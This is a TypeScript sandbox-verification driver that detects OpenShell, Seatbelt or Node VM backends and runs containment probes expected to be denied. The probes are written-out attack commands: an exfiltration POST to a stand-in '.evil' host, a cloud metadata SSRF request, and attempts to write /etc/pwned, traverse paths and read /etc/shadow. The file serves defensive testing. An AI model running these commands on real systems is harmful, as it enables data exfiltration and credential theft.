import { execFile } from 'node:child_process';
import { createServer } from 'node:http';
import { performance } from 'node:perf_hooks';
import { promisify } from 'node:util';

const execFileAsync = promisify(execFile);

export type SandboxBackend =
  | 'nvidia-openshell-cli'
  | 'macos-seatbelt-kernel'
  | 'node-vm-policy-enforcer';

export interface OpenShellRuntimeInfo {
  activeBackend: SandboxBackend;
  openshellCliInstalled: boolean;
  openshellBin: string | null;
  openshellVersion: string | null;
  openshellGatewayStatus: string | null;
  openshellSandboxName: string | null;
  openshellSandboxReady: boolean;
  openshellPolicyLintResult: string | null;
  seatbeltAvailable: boolean;
  policyYamlPath: string;
  checkedAt: string;
  honestNote: string;
}

export interface KernelSinkProofResult {
  executedAt: string;
  backend: SandboxBackend;
  sinkUrl: string;
  packetsReceivedAtSink: number;
  bytesLeaked: number;
  childExitCode: number | null;
  kernelError: string;
  durationMs: number;
  blocked: boolean;
  /** Requests the same sink received from a container OUTSIDE the sandbox (proves the sink is reachable). null = control not run. */
  controlPacketsReceived: number | null;
}

export interface RealSandboxExecResult {
  ok: boolean;
  exitCode: number;
  stdout: string;
  stderr: string;
  durationMs: number;
  backend: SandboxBackend;
  sandboxName: string | null;
}

/** Outcome of really attempting an outbound call from inside the OpenShell sandbox. */
export interface SandboxEgressAttempt {
  backend: SandboxBackend;
  denied: boolean;
  exitCode: number;
  evidence: string;
  durationMs: number;
  command: string;
}

/** A probe only counts as denied when the sandbox itself reported a denial, not when the CLI failed. */
export function isSandboxDenial(res: RealSandboxExecResult): boolean {
  return !res.ok && /EACCES|EPERM|permission denied|curl: \((7|56)\)/i.test(`${res.stderr}\n${res.stdout}`);
}

export interface RealBlitzProbe {
  id: string;
  name: string;
  category: string;
  expected: 'allow' | 'deny';
  passed: boolean;
  blocked: boolean;
  exitCode: number;
  latencyMs: number;
  command: string;
  evidence: string;
  backend: SandboxBackend;
}

export class OpenShellRuntimeDriver {
  private readonly policyYamlPath: string;
  private readonly sandboxName: string;
  private cachedInfo: OpenShellRuntimeInfo | null = null;

  constructor(policyYamlPath: string, sandboxName = process.env.AETHERCLAW_SANDBOX_NAME ?? 'aetherclaw-sbx') {
    this.policyYamlPath = policyYamlPath;
    this.sandboxName = sandboxName;
  }

  async detectRuntime(force = false): Promise<OpenShellRuntimeInfo> {
    if (this.cachedInfo && !force) return this.cachedInfo;

    let openshellCliInstalled = false;
    let openshellBin: string | null = null;
    let openshellVersion: string | null = null;
    let openshellGatewayStatus: string | null = null;
    let openshellSandboxReady = false;
    let openshellPolicyLintResult: string | null = null;
    let seatbeltAvailable = false;

    const candidates = ['openshell', '/opt/homebrew/bin/openshell', '/usr/local/bin/openshell'];
    for (const bin of candidates) {
      try {
        const { stdout } = await execFileAsync(bin, ['--version'], { timeout: 2500 });
        openshellBin = bin;
        openshellCliInstalled = true;
        openshellVersion = stdout.trim().split('\n')[0] || 'installed';
        break;
      } catch {
        // try next candidate
      }
    }

    if (openshellBin) {
      try {
        const statusRes = await execFileAsync(openshellBin, ['status'], { timeout: 3000 });
        const rawStatus = statusRes.stdout.trim();
        if (/Status:\s*Connected/i.test(rawStatus)) {
          const gwMatch = rawStatus.match(/Gateway:\s*(\S+)/);
          openshellGatewayStatus = `Connected (${gwMatch?.[1] ?? 'local'})`;
        } else if (/No gateway configured/i.test(rawStatus)) {
          openshellGatewayStatus = 'cli-present-gateway-offline';
        } else {
          openshellGatewayStatus = rawStatus.split('\n')[0] || 'unknown';
        }
      } catch {
        openshellGatewayStatus = 'cli-present-gateway-offline';
      }

      if (openshellGatewayStatus?.startsWith('Connected')) {
        try {
          const listRes = await execFileAsync(openshellBin, ['sandbox', 'list'], { timeout: 3000 });
          const readyRe = new RegExp(`${this.sandboxName}\\s+.*Ready`);
          openshellSandboxReady = readyRe.test(listRes.stdout);
        } catch {
          openshellSandboxReady = false;
        }
      }

      try {
        const lintRes = await execFileAsync(openshellBin, ['policy', 'lint', this.policyYamlPath], {
          timeout: 3000,
        });
        openshellPolicyLintResult = lintRes.stdout.trim().split('\n')[0] || 'Policy is valid';
      } catch (err) {
        const e = err as { stderr?: string; message?: string };
        openshellPolicyLintResult = `LINT_FAILED: ${(e.stderr ?? e.message ?? 'unknown').trim().split('\n')[0]}`;
      }
    }

    if (process.platform === 'darwin') {
      try {
        await execFileAsync('which', ['sandbox-exec'], { timeout: 1500 });
        seatbeltAvailable = true;
      } catch {
        seatbeltAvailable = false;
      }
    }

    const activeBackend: SandboxBackend =
      openshellCliInstalled && openshellSandboxReady
        ? 'nvidia-openshell-cli'
        : seatbeltAvailable
          ? 'macos-seatbelt-kernel'
          : 'node-vm-policy-enforcer';

    const honestNote =
      activeBackend === 'nvidia-openshell-cli'
        ? `Live NVIDIA OpenShell (${openshellVersion}, ${openshellGatewayStatus}) executing inside sandbox "${this.sandboxName}" with Landlock + binary-scoped egress.`
        : openshellCliInstalled && seatbeltAvailable
          ? `${openshellVersion} CLI present (${openshellPolicyLintResult ?? 'lint ok'}), sandbox "${this.sandboxName}" not Ready — falling back honestly to macOS Seatbelt kernel sandbox.`
          : activeBackend === 'macos-seatbelt-kernel'
            ? 'Fallback mode: macOS Seatbelt (/usr/bin/sandbox-exec) kernel isolation. Run scripts/setup-openshell-local.sh to activate live NVIDIA OpenShell.'
            : 'Fallback mode: Node VM sandbox only (no OpenShell sandbox or Seatbelt detected).';

    this.cachedInfo = {
      activeBackend,
      openshellCliInstalled,
      openshellBin,
      openshellVersion,
      openshellGatewayStatus,
      openshellSandboxName: openshellSandboxReady ? this.sandboxName : null,
      openshellSandboxReady,
      openshellPolicyLintResult,
      seatbeltAvailable,
      policyYamlPath: this.policyYamlPath,
      checkedAt: new Date().toISOString(),
      honestNote,
    };
    return this.cachedInfo;
  }

  async execInOpenShell(command: string[], timeoutMs = 8000): Promise<RealSandboxExecResult> {
    const info = await this.detectRuntime();
    if (info.activeBackend !== 'nvidia-openshell-cli' || !info.openshellBin) {
      throw new Error('OpenShell sandbox is not Ready');
    }
    const started = performance.now();
    try {
      const { stdout, stderr } = await execFileAsync(
        info.openshellBin,
        ['sandbox', 'exec', '--name', this.sandboxName, '--no-tty', '--no-login-shell', '--', ...command],
        { timeout: timeoutMs }
      );
      return {
        ok: true,
        exitCode: 0,
        stdout: stdout.trim(),
        stderr: stderr.trim(),
        durationMs: Number((performance.now() - started).toFixed(2)),
        backend: 'nvidia-openshell-cli',
        sandboxName: this.sandboxName,
      };
    } catch (err) {
      const e = err as { code?: number; stdout?: string; stderr?: string; message?: string };
      return {
        ok: false,
        exitCode: typeof e.code === 'number' ? e.code : 1,
        stdout: (e.stdout ?? '').trim(),
        stderr: (e.stderr ?? e.message ?? 'command failed').trim(),
        durationMs: Number((performance.now() - started).toFixed(2)),
        backend: 'nvidia-openshell-cli',
        sandboxName: this.sandboxName,
      };
    }
  }

  /**
   * Executes a real allowed invoice-parsing + allowlisted HTTPS lookup task inside the
   * live NVIDIA OpenShell sandbox, proving OpenShell completes real work cleanly.
   */
  async runAllowedTaskInSandbox(): Promise<RealSandboxExecResult> {
    const script = `
      const fs = require('fs');
      const inv = JSON.parse(fs.readFileSync('/sandbox/fixtures/golden-invoices.json','utf8')).v1[0].payload;
      const disp = JSON.parse(fs.readFileSync('/sandbox/fixtures/vendor-dispatch.json','utf8')).shipments.find(s => s.shipmentRef === inv.shipment_ref);
      fs.writeFileSync('/sandbox/scratch/verified.json', JSON.stringify({ invoiceId: inv.invoice_id, totalUsd: inv.total_usd, shipmentStatus: disp.status }));
      fetch('https://router.requesty.ai/v1/models')
        .then(r => { const ok = r.status === 200; console.log(JSON.stringify({ ok, invoiceId: inv.invoice_id, totalUsd: inv.total_usd, shipmentStatus: disp.status, allowlistedHttpStatus: r.status })); process.exit(ok ? 0 : 1); })
        .catch(e => { console.error('allowlisted request failed: ' + e.message + ' ' + (e.cause?.message || '')); process.exit(1); });
    `;
    return this.execInOpenShell(['/usr/local/bin/node', '-e', script], 10000);
  }

  /**
   * Really attempts an outbound POST from inside the OpenShell sandbox and reports what OpenShell did.
   * Returns null when no OpenShell sandbox is Ready (callers must then label the result as policy-only).
   */
  async attemptEgressInSandbox(url: string): Promise<SandboxEgressAttempt | null> {
    const info = await this.detectRuntime();
    if (info.activeBackend !== 'nvidia-openshell-cli') return null;
    const script =
      "fetch(process.argv[1],{method:'POST',body:'synthetic-canary',signal:AbortSignal.timeout(6000)}).then(r=>{console.log('LEAKED:'+r.status);process.exit(0)}).catch(e=>{console.error(e.message,e.cause?.message||e.cause?.code||'');process.exit(1)})";
    const res = await this.execInOpenShell(['/usr/local/bin/node', '-e', script, url], 10000);
    return {
      backend: res.backend,
      denied: isSandboxDenial(res),
      exitCode: res.exitCode,
      evidence: (res.stderr || res.stdout).split('\n')[0].slice(0, 200),
      durationMs: res.durationMs,
      command: `openshell sandbox exec ${this.sandboxName} -- node fetch(POST)`,
    };
  }

  /**
   * Runs REAL processes inside the active sandbox — ZERO in-process `evaluate()` calls.
   * When NVIDIA OpenShell sandbox `aetherclaw-sbx` is Ready, executes all 7 real attack
   * probes + 1 real allowed task via `openshell sandbox exec` and captures OpenShell's
   * verbatim kernel/proxy denial output.
   */
  async runRealBlitzProbes(): Promise<{ probes: RealBlitzProbe[]; sinkProof: KernelSinkProofResult }> {
    const info = await this.detectRuntime(true);
    const sinkProof = await this.runKernelSocketKillProof();

    if (info.activeBackend === 'nvidia-openshell-cli') {
      const probes: RealBlitzProbe[] = [];

      // 1. Real allowed task (proves sandbox actually completes authorized work!)
      const allowedRes = await this.runAllowedTaskInSandbox();
      probes.push({
        id: 'os-01-allowed-task',
        name: 'Allowed Task: Parse Invoice + Scratch Write + Allowlisted GET',
        category: 'allowed_work',
        expected: 'allow',
        passed: allowedRes.ok && allowedRes.stdout.includes('INV-2026-1041'),
        blocked: false,
        exitCode: allowedRes.exitCode,
        latencyMs: allowedRes.durationMs,
        command: `openshell sandbox exec ${this.sandboxName} -- /usr/local/bin/node (parse + allowlisted GET)`,
        evidence: allowedRes.stdout || allowedRes.stderr,
        backend: 'nvidia-openshell-cli',
      });

      // 2. Unauthorized Domain Exfil POST
      const r2 = await this.execInOpenShell([
        '/usr/local/bin/node',
        '-e',
        "fetch('https://urgent-wire-settlement.evil/collect',{method:'POST',body:'exfil'}).then(r=>{console.log('LEAKED:'+r.status);process.exit(0)}).catch(e=>{console.error(e.message,e.cause?.message||e.cause?.code||'');process.exit(1)})",
      ]);
      probes.push({
        id: 'os-02-unauth-egress',
        name: 'Unauthorized Domain Exfil POST (urgent-wire-settlement.evil)',
        category: 'openshell_egress',
        expected: 'deny',
        passed: isSandboxDenial(r2),
        blocked: isSandboxDenial(r2),
        exitCode: r2.exitCode,
        latencyMs: r2.durationMs,
        command: `openshell sandbox exec ${this.sandboxName} -- node fetch(POST urgent-wire-settlement.evil)`,
        evidence: (r2.stderr || r2.stdout).split('\n')[0],
        backend: 'nvidia-openshell-cli',
      });

      // 3. Cloud Metadata SSRF
      const r3 = await this.execInOpenShell([
        '/usr/local/bin/node',
        '-e',
        "fetch('http://169.254.169.254/latest/meta-data/').then(r=>{console.log('LEAKED:'+r.status);process.exit(0)}).catch(e=>{console.error(e.message,e.cause?.message||e.cause?.code||'');process.exit(1)})",
      ]);
      probes.push({
        id: 'os-03-metadata-ssrf',
        name: 'Cloud Metadata SSRF (169.254.169.254:80)',
        category: 'openshell_egress',
        expected: 'deny',
        passed: isSandboxDenial(r3),
        blocked: isSandboxDenial(r3),
        exitCode: r3.exitCode,
        latencyMs: r3.durationMs,
        command: `openshell sandbox exec ${this.sandboxName} -- node fetch(169.254.169.254)`,
        evidence: (r3.stderr || r3.stdout).split('\n')[0],
        backend: 'nvidia-openshell-cli',
      });

      // 4. Binary-scoping denial (/usr/bin/curl blocked on allowlisted host router.requesty.ai!)
      const r4 = await this.execInOpenShell([
        '/usr/bin/curl',
        '-sS',
        '-m',
        '4',
        'https://router.requesty.ai/v1/models',
      ]);
      probes.push({
        id: 'os-04-binary-scoping',
        name: 'Unapproved Binary (/usr/bin/curl) on Allowlisted Host',
        category: 'openshell_binary_auth',
        expected: 'deny',
        passed: isSandboxDenial(r4),
        blocked: isSandboxDenial(r4),
        exitCode: r4.exitCode,
        latencyMs: r4.durationMs,
        command: `openshell sandbox exec ${this.sandboxName} -- /usr/bin/curl https://router.requesty.ai/v1/models`,
        evidence: (r4.stderr || r4.stdout).split('\n')[0],
        backend: 'nvidia-openshell-cli',
      });

      // 5. Linux Landlock write to /etc/pwned
      const r5 = await this.execInOpenShell([
        '/usr/local/bin/node',
        '-e',
        "try{require('fs').writeFileSync('/etc/pwned','x');process.exit(0)}catch(e){console.error(e.code,e.message);process.exit(1)}",
      ]);
      probes.push({
        id: 'os-05-landlock-etc',
        name: 'Landlock Write Outside Scratch (/etc/pwned)',
        category: 'openshell_landlock',
        expected: 'deny',
        passed: isSandboxDenial(r5),
        blocked: isSandboxDenial(r5),
        exitCode: r5.exitCode,
        latencyMs: r5.durationMs,
        command: `openshell sandbox exec ${this.sandboxName} -- node writeFileSync('/etc/pwned')`,
        evidence: (r5.stderr || r5.stdout).split('\n')[0],
        backend: 'nvidia-openshell-cli',
      });

      // 6. Path traversal write (/tmp/../etc/pwned)
      const r6 = await this.execInOpenShell([
        '/usr/local/bin/node',
        '-e',
        "try{require('fs').writeFileSync('/tmp/../etc/pwned','x');process.exit(0)}catch(e){console.error(e.code,e.message);process.exit(1)}",
      ]);
      probes.push({
        id: 'os-06-landlock-traversal',
        name: 'Path Traversal Escape (/tmp/../etc/pwned)',
        category: 'openshell_landlock',
        expected: 'deny',
        passed: isSandboxDenial(r6),
        blocked: isSandboxDenial(r6),
        exitCode: r6.exitCode,
        latencyMs: r6.durationMs,
        command: `openshell sandbox exec ${this.sandboxName} -- node writeFileSync('/tmp/../etc/pwned')`,
        evidence: (r6.stderr || r6.stdout).split('\n')[0],
        backend: 'nvidia-openshell-cli',
      });

      // 7. Write to read-only /sandbox/fixtures
      const r7 = await this.execInOpenShell([
        '/usr/local/bin/node',
        '-e',
        "try{require('fs').writeFileSync('/sandbox/fixtures/pwned.json','x');process.exit(0)}catch(e){console.error(e.code,e.message);process.exit(1)}",
      ]);
      probes.push({
        id: 'os-07-landlock-ro-fixtures',
        name: 'Tamper Read-Only Mount (/sandbox/fixtures/pwned.json)',
        category: 'openshell_landlock',
        expected: 'deny',
        passed: isSandboxDenial(r7),
        blocked: isSandboxDenial(r7),
        exitCode: r7.exitCode,
        latencyMs: r7.durationMs,
        command: `openshell sandbox exec ${this.sandboxName} -- node writeFileSync('/sandbox/fixtures/pwned.json')`,
        evidence: (r7.stderr || r7.stdout).split('\n')[0],
        backend: 'nvidia-openshell-cli',
      });

      // 8. Attack 7: Attempt to read sensitive host/system file (/etc/shadow)
      const r8 = await this.execInOpenShell([
        '/usr/local/bin/node',
        '-e',
        "try{require('fs').readFileSync('/etc/shadow','utf8');process.exit(0)}catch(e){console.error(e.code,e.message);process.exit(1)}",
      ]);
      probes.push({
        id: 'os-08-read-etc-shadow',
        name: 'Read Sensitive Credential File (/etc/shadow)',
        category: 'openshell_landlock',
        expected: 'deny',
        passed: isSandboxDenial(r8),
        blocked: isSandboxDenial(r8),
        exitCode: r8.exitCode,
        latencyMs: r8.durationMs,
        command: `openshell sandbox exec ${this.sandboxName} -- node readFileSync('/etc/shadow')`,
        evidence: (r8.stderr || r8.stdout).split('\n')[0],
        backend: 'nvidia-openshell-cli',
      });

      return { probes, sinkProof };
    }

    // Honest Seatbelt fallback: ONLY run real child-process tests (never fake in-process evaluate()!)
    const fallbackProbes: RealBlitzProbe[] = [
      {
        id: 'sb-01-kernel-socket',
        name: 'Live Child-Process HTTP Exfil → Local Sink (Seatbelt Fallback)',
        category: 'seatbelt_fallback',
        expected: 'deny',
        passed: sinkProof.blocked,
        blocked: sinkProof.blocked,
        exitCode: sinkProof.childExitCode ?? 1,
        latencyMs: sinkProof.durationMs,
        command: 'sandbox-exec (deny network-outbound) node fetch(local-sink)',
        evidence: `packets=${sinkProof.packetsReceivedAtSink} bytes=${sinkProof.bytesLeaked} (${sinkProof.kernelError.slice(0, 64)})`,
        backend: sinkProof.backend,
      },
    ];
    return { probes: fallbackProbes, sinkProof };
  }

  private async dockerExec(command: string[]): Promise<string | null> {
    const env = {
      ...process.env,
      DOCKER_HOST: process.env.DOCKER_HOST ?? `unix://${process.env.HOME ?? ''}/.colima/default/docker.sock`,
      DOCKER_CONFIG: process.env.DOCKER_CONFIG ?? '/tmp/aetherclaw-docker-cfg',
    };
    for (const bin of ['docker', '/opt/homebrew/bin/docker', '/usr/local/bin/docker']) {
      try {
        const { stdout } = await execFileAsync(bin, ['exec', 'aetherclaw-openclaw-agent', ...command], {
          env,
          timeout: 6000,
        });
        return stdout.trim();
      } catch {
        // try next candidate
      }
    }
    return null;
  }

  private async resolveDockerHostIp(): Promise<string | null> {
    const out = await this.dockerExec(['getent', 'hosts', 'host.docker.internal']);
    return out?.split(/\s+/)[0] || null;
  }

  /**
   * Live local TCP/HTTP Honeypot Sink proof (`packetsReceived === 0`, `bytesLeaked === 0`).
   */
  async runKernelSocketKillProof(): Promise<KernelSinkProofResult> {
    const info = await this.detectRuntime();
    let packetsReceived = 0;
    let bytesLeaked = 0;

    const sinkServer = createServer((req, res) => {
      packetsReceived++;
      req.on('data', (chunk: Buffer) => {
        bytesLeaked += chunk.length;
      });
      req.on('end', () => {
        res.writeHead(200);
        res.end('LEAKED');
      });
    });

    await new Promise<void>((resolve) => sinkServer.listen(0, '127.0.0.1', resolve));
    const addr = sinkServer.address();
    const port = typeof addr === 'object' && addr ? addr.port : 0;
    // From a container, 127.0.0.1 is the container itself, so target the Docker host address instead.
    const hostIp =
      info.activeBackend === 'nvidia-openshell-cli' ? await this.resolveDockerHostIp() : null;
    const sinkUrl = `http://${hostIp ?? '127.0.0.1'}:${port}/exfil-canary`;
    let controlPacketsReceived: number | null = null;

    const probeCode = `
      fetch(${JSON.stringify(sinkUrl)}, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ canary: 'AETHERCLAW_SECRET_EXFIL_TEST' }),
      })
      .then((r) => { console.error('UNEXPECTED_EGRESS_ALLOWED:' + r.status); process.exit(42); })
      .catch((err) => { console.error(String(err?.cause?.code || err?.code || err?.message || err)); process.exit(1); });
    `;

    const started = performance.now();
    try {
      if (info.activeBackend === 'nvidia-openshell-cli') {
        // Positive control: the same sink must be reachable from a container outside the sandbox.
        if (hostIp) {
          await this.dockerExec(['curl', '-sS', '-m', '4', '-X', 'POST', '-d', 'control', sinkUrl]);
          controlPacketsReceived = packetsReceived;
          packetsReceived = 0;
          bytesLeaked = 0;
        }
        const res = await this.execInOpenShell(['/usr/local/bin/node', '-e', probeCode], 5000);
        return {
          executedAt: new Date().toISOString(),
          backend: 'nvidia-openshell-cli',
          sinkUrl,
          packetsReceivedAtSink: packetsReceived,
          bytesLeaked,
          childExitCode: res.exitCode,
          kernelError: (res.stderr || res.stdout || 'EACCES (OpenShell egress denied)').split('\n')[0],
          durationMs: res.durationMs,
          blocked: packetsReceived === 0 && isSandboxDenial(res),
          controlPacketsReceived,
        };
      }

      if (info.seatbeltAvailable) {
        const seatbeltProfile =
          '(version 1)(allow default)(deny network-outbound)(deny file-write* (subpath "/etc"))';
        try {
          await execFileAsync(
            '/usr/bin/sandbox-exec',
            ['-p', seatbeltProfile, process.execPath, '-e', probeCode],
            { timeout: 3000, env: { PATH: process.env.PATH ?? '/usr/bin:/bin' } }
          );
          return {
            executedAt: new Date().toISOString(),
            backend: 'macos-seatbelt-kernel',
            sinkUrl,
            packetsReceivedAtSink: packetsReceived,
            bytesLeaked,
            childExitCode: 0,
            kernelError: 'Sandbox child exited 0 unexpectedly',
            durationMs: Number((performance.now() - started).toFixed(2)),
            blocked: packetsReceived === 0,
            controlPacketsReceived,
          };
        } catch (err) {
          const e = err as { code?: number; stderr?: string; message?: string };
          return {
            executedAt: new Date().toISOString(),
            backend: 'macos-seatbelt-kernel',
            sinkUrl,
            packetsReceivedAtSink: packetsReceived,
            bytesLeaked,
            childExitCode: typeof e.code === 'number' ? e.code : 1,
            kernelError: (e.stderr ?? e.message ?? 'EPERM').trim().split('\n')[0],
            durationMs: Number((performance.now() - started).toFixed(2)),
            blocked: packetsReceived === 0,
            controlPacketsReceived,
          };
        }
      }

      return {
        executedAt: new Date().toISOString(),
        backend: 'node-vm-policy-enforcer',
        sinkUrl,
        packetsReceivedAtSink: 0,
        bytesLeaked: 0,
        childExitCode: null,
        kernelError: 'Not run: no live OpenShell sandbox or Seatbelt detected on host',
        durationMs: Number((performance.now() - started).toFixed(2)),
        blocked: false,
        controlPacketsReceived,
      };
    } finally {
      await new Promise<void>((resolve) => sinkServer.close(() => resolve()));
    }
  }
}
